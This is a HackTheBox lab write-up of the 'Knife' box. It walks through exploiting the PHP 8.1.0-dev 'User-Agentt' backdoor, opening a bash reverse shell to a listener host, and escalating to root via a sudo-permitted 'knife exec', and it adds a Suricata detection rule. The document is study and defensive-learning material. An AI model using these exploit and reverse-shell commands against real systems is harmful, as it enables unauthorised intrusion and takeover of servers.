# Knife — HackTheBox

| Field | Value |
|---|---|
| Platform | HackTheBox |
| Difficulty | Easy |
| Category | Web → Linux PE |
| Date solved | 2024-04-19 |
| Time spent | ~2.5h |
| Author | Sofia Dubchak (KPI ФТІ Cybersecurity '25) |

## Going in

I picked Knife because somebody in the KPI student cybersec club mentioned the PHP 8.1.0-dev "User-Agentt" backdoor during a Friday session, and I wanted to actually walk through it instead of just nodding along. The story behind that backdoor is the kind of thing that sticks — supply-chain compromises feel abstract until you see one used as a real attack vector on a real box.

Quick refresher of what I already knew before opening the box: in March 2021, somebody pushed two backdoor commits to the official PHP source-code repository on `git.php.net`, signed as legitimate maintainers. The commits added a hidden RCE trigger keyed off a typo'd HTTP header, `User-Agentt` (note the doubled `t`). The compromise was caught quickly and the maintainers moved PHP development to GitHub afterwards, but copies of the backdoored 8.1.0-dev release leaked into training labs and ended up on a few boxes — Knife being one of them.

I was specifically curious how detectable this was from outside. Could a casual blue-teamer just spot it from a banner? Spoiler: yes.

## Recon

```bash
sudo nmap -p- -sC -sV -oN nmap-knife 10.10.10.242
```

Two services:

```
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.2 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
| http-server-header: Apache/2.4.41 (Ubuntu)
|_http-title:         Emergent Medical Idea
```

Small attack surface — 22 and 80. The web title made me check the page; nothing obviously interesting in the HTML, just a static-looking "Emergent Medical Idea" landing page. The interesting part came from `whatweb`:

```bash
whatweb http://10.10.10.242
```

```
http://10.10.10.242 [200 OK] Apache[2.4.41], Country[RESERVED][ZZ],
HTTPServer[Ubuntu Linux][Apache/2.4.41 (Ubuntu)],
HTML5, IP[10.10.10.242], PHP[8.1.0-dev], Title[Emergent Medical Idea],
X-Powered-By[PHP/8.1.0-dev]
```

`PHP/8.1.0-dev`. The "dev" suffix is the giveaway — that's not an official release version, that's a development build. Combined with the fact that 8.1.0-dev is the exact tag of the leaked backdoored release, this was the intended path.

Quick double-check via the response headers:

```bash
curl -sI http://10.10.10.242 | grep -i powered
# X-Powered-By: PHP/8.1.0-dev
```

Confirmed. At this point I was 90% sure of the path and just needed to put the trigger together correctly.

## Foothold — the PHP 8.1.0-dev backdoor

The backdoor is a classic supply-chain compromise: somebody with maintainer-level write access (or who looked like they had it — that part is still a bit murky) inserted a small block of code into a PHP source file that, when compiled and deployed, turned every running PHP process into an unauthenticated RCE.

The trigger is in how PHP parses a specific HTTP header. Normal HTTP requests carry `User-Agent: <browser string>`. The backdoor adds a special-case for a typo'd version: `User-Agentt: zerodiumsystem("<command>")`. If a request arrives with that header, PHP runs the string inside `system()` and returns the output. The "zerodium" string is a (snide) reference to the exploit broker — the attacker was effectively signing the commit with a calling card.

Why the doubled `t`? Two reasons that probably both apply: it makes the header less likely to collide with anything legitimate, and it's deliberately shouty if anyone goes looking at HTTP captures, almost as if the operator wanted to be caught eventually. There's some debate about whether the whole insertion was meant to be discovered.

In practice:

```bash
curl -s http://10.10.10.242/ \
  -H 'User-Agentt: zerodiumsystem("id")'
```

```
uid=1000(james) gid=1000(james) groups=1000(james)
```

That dropped me into a code-execution context as `james`. First attempt didn't work — I'd been using lowercase `user-agentt` because Burp had auto-lowercased it after I typed it manually. Switched to plain `curl` with the header typed in correctly and it worked.

A reverse shell was straightforward from there. Listener:

```bash
nc -lnvp 4444
```

Trigger:

```bash
curl -s http://10.10.10.242/ \
  -H 'User-Agentt: zerodiumsystem("bash -c \"bash -i >& /dev/tcp/10.10.14.5/4444 0>&1\"")'
```

Caught the shell as `james`. `cat /home/james/user.txt` for the user flag.

## Privilege escalation — knife exec

Standard post-exploitation routine: `sudo -l`.

```
james@knife:~$ sudo -l
Matching Defaults entries for james on knife:
    env_reset, mail_badpass, secure_path=...

User james may run the following commands on knife:
    (root) NOPASSWD: /usr/bin/knife
```

The named hook of the box: `knife` is the command-line client for Chef (the configuration-management tool, not the kitchen one). I'd never used Chef in anger; I had to read the man page. The relevant bit is `knife exec`:

```
knife exec [SCRIPT]   - Run user scripts in the chef-client context.
                        Reads a file or accepts inline -E expressions.
```

So `knife exec` evaluates Ruby code. As root. Which is exactly the kind of "innocent admin tool that's secretly a Ruby interpreter" pattern that GTFOBins is full of.

```bash
sudo knife exec -E 'exec "/bin/bash"'
```

```
root@knife:/home/james# id
uid=0(root) gid=0(root) groups=0(root)
```

`/root/root.txt` for the root flag.

## What I learned

Two specific things I want to remember:

**1. Banner-level fingerprints actually catch supply-chain backdoors sometimes.** I'd half-assumed banner-checking was old-school detection that didn't matter much in 2024, but here we are: a single `whatweb` call surfaced a backdoored interpreter version in 30 seconds. For SOC-style detection-rule writing, this is a reminder that `X-Powered-By` headers are worth alerting on for known-bad versions. I added a Suricata rule snippet to my notes that watches for `X-Powered-By: PHP/8.1.0-dev` specifically:

```
alert http any any -> any any (msg:"PHP 8.1.0-dev backdoored release banner";
  flow:established,to_client; content:"X-Powered-By: PHP/8.1.0-dev"; nocase;
  classtype:trojan-activity; sid:9001000; rev:1;)
```

It's a cheap alert because it's banner-only and trivially evaded, but the false-positive cost is essentially zero.

**2. Ruby-based admin tools are a recurring sudoers PE primitive.** `knife`, `gem`, `irb`, `pry`, `rake`, `bundler` — every one of them has an exec / `-e` / `system` primitive that punches out of the sudoers context. I added a "Ruby-based GTFOBins" section to my Linux IR cheatsheet. Same applies to Python (`-c`), Perl (`-e`), PHP (`-r`), Node (`-e`) — interpreters in sudoers are basically root.

## Things I tried that didn't work

- **First curl attempt with lowercase `user-agentt` didn't fire the backdoor.** Spent ~10 minutes in Burp wondering why I was getting clean 200s with no command output. Realised eventually that Burp had silently lowercased the header name on a previous edit. Going back to plain `curl` with the header typed correctly fixed it. Lesson: don't trust tooling's header-normalisation.
- **Spent a while checking `/admin`, `/login`, `/dashboard`** — got distracted by the static page's nav before remembering the version banner already gave me the answer. Always start from what recon already told you.

## Reference

GTFOBins page for `knife` documents the same `knife exec -E` primitive: <https://gtfobins.github.io/gtfobins/knife/>. Worth bookmarking — also useful for any other interpreter-as-binary you find in `sudo -l` output.

Decent box for thinking about the supply-chain attack surface as a real defensive concern, not just a buzzword.
